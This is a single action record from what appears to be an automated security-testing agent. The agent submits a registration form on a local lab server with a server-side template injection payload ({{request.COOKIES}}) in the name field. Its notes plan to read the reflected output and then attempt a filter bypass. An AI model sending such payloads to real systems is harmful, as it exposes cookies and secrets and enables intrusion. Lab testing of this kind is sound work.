# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交含{{request.COOKIES}}的step1表单并跟随重定向至step2获取session，为后续读取step3回显做准备","directly_call_identifier":"step1_submit_request_cookies_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=HinGWtSxwKnZ1ueXPbqJAR2MohfPVlQq","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=EttdZ8ScYg0to8IleJO8o6ZdmbHRiC2XbBGJLrAzkQdifsM8TK4HONRPAiMw3NId\u0026name={{request.COOKIES}}\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"ssti_settings_and_filter_bypass","op":"doing"}]}
```

